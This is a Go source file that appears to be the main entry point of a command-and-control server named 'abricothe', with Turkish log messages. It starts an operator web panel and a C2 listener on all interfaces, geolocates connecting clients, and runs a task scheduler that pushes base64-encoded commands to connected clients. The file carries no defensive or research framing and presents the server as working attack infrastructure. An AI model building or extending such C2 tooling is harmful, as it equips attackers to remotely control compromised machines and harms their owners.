package main

import (
	"context"
	"embed"
	"errors"
	"fmt"
	"io/fs"
	"log"
	"net"
	"net/http"
	"os"
	"os/signal"
	"path/filepath"
	"sync"
	"sync/atomic"
	"syscall"
	"time"

	"abricothe/internal/api"
	"abricothe/internal/c2"
	"abricothe/internal/config"
	"abricothe/internal/geo"
	"abricothe/internal/tasks"
)

var staticFS embed.FS

func main() {
	logger := log.New(os.Stdout, "[abricothe] ", log.LstdFlags)

	root, err := os.Getwd()
	if err != nil {
		logger.Fatalf("çalışma dizini belirlenemedi: %v", err)
	}

	ctx, stop := signal.NotifyContext(context.Background(), os.Interrupt, syscall.SIGTERM)
	defer stop()

	for _, d := range []string{"data", "build"} {
		if err := os.MkdirAll(filepath.Join(root, d), 0o755); err != nil {
			logger.Fatalf("%s/ oluşturulamadı: %v", d, err)
		}
	}

	store, err := config.Open(filepath.Join(root, "config.json"))
	if err != nil {
		logger.Printf("config uyarısı: %v", err)
	}
	if store == nil {
		logger.Fatalf("config.json açılamadı")
	}
	cfg := store.Get()
	logger.Printf("config: panel %s:%d, c2 0.0.0.0:%d", cfg.Bind, cfg.PanelPort, cfg.C2Port)

	geoResolver := geo.New()
	defer geoResolver.Close()

	c2srv := c2.New(root, geoResolver, logger)
	defer c2srv.Close()

	c2runner := &c2TaskRunner{s: c2srv}
	tasksStore := tasks.New(root, c2runner)
	if err := tasksStore.Init(); err != nil {
		logger.Printf("tasks yükleme uyarısı: %v", err)
	}
	tasksStore.Start()
	defer tasksStore.Stop()

	c2srv.SetOnConnect(func(id string) {
		tasksStore.ApplyNewClient(id)
	})

	var publicIP atomic.Value
	publicIP.Store("")
	go func() {
		for {
			if ip := geo.PublicIP(ctx); ip != "" {
				publicIP.Store(ip)
				logger.Printf("public ip: %s", ip)
			}
			select {
			case <-ctx.Done():
				return
			case <-time.After(time.Hour):
			}
		}
	}()

	var panelMu sync.Mutex
	var panelLn net.Listener
	panelSrv := &http.Server{
		ReadHeaderTimeout: 15 * time.Second,
		Handler:           nil,
	}
	restartPanel := func(bind string, port int) error {
		addr := fmt.Sprintf("%s:%d", bind, port)
		ln, err := net.Listen("tcp", addr)
		if err != nil {
			return fmt.Errorf("panel dinleyicisi başlatılamadı (%s): %v", addr, err)
		}
		panelMu.Lock()
		old := panelLn
		panelLn = ln
		panelMu.Unlock()
		if old != nil {
			_ = old.Close()
		}
		go func() {
			if err := panelSrv.Serve(ln); err != nil && !errors.Is(err, http.ErrServerClosed) {
				logger.Printf("panel serve: %v", err)
			}
		}()
		return nil
	}

	staticSub, err := fs.Sub(staticFS, "static")
	if err != nil {
		logger.Fatalf("static embed açılamadı: %v", err)
	}
	handler := api.New(api.Deps{
		Root:   root,
		Store:  store,
		C2:     c2srv,
		Static: staticSub,
		Log:    logger,
		RestartC2: func(port int) error {
			return c2srv.Start(port)
		},
		RestartPanel: restartPanel,
		AutoPublicIP: func() string {
			v, _ := publicIP.Load().(string)
			return v
		},
	})
	panelSrv.Handler = handler

	if err := restartPanel(cfg.Bind, cfg.PanelPort); err != nil {
		logger.Fatalf("%v", err)
	}
	if err := c2srv.Start(cfg.C2Port); err != nil {
		logger.Fatalf("%v", err)
	}
	logger.Printf("panel: http://%s:%d", cfg.Bind, cfg.PanelPort)

	<-ctx.Done()
	stop()
	logger.Printf("kapanıyor...")

	shutdownCtx, cancel := context.WithTimeout(context.Background(), 5*time.Second)
	defer cancel()
	if err := panelSrv.Shutdown(shutdownCtx); err != nil {
		logger.Printf("panel kapanış hatası: %v", err)
	}
	c2srv.Close()
	if err := store.Save(); err != nil {
		logger.Printf("config kaydedilemedi: %v", err)
	}
	logger.Printf("kapatıldı")
}

type c2TaskRunner struct {
	s *c2.Server
}

func (r *c2TaskRunner) Send(id, cmd, argsB64 string) (status, payload string, err error) {
	res, err := r.s.SendCommand(id, cmd, argsB64, c2.CommandTimeout(cmd))
	if err != nil {
		return "", "", err
	}
	return res.Status, res.Payload, nil
}

func (r *c2TaskRunner) Online(id string) bool {
	info, ok := r.s.Info(id)
	return ok && info.Online
}

func (r *c2TaskRunner) Event(msg string) {
	r.s.AddEvent(msg)
}
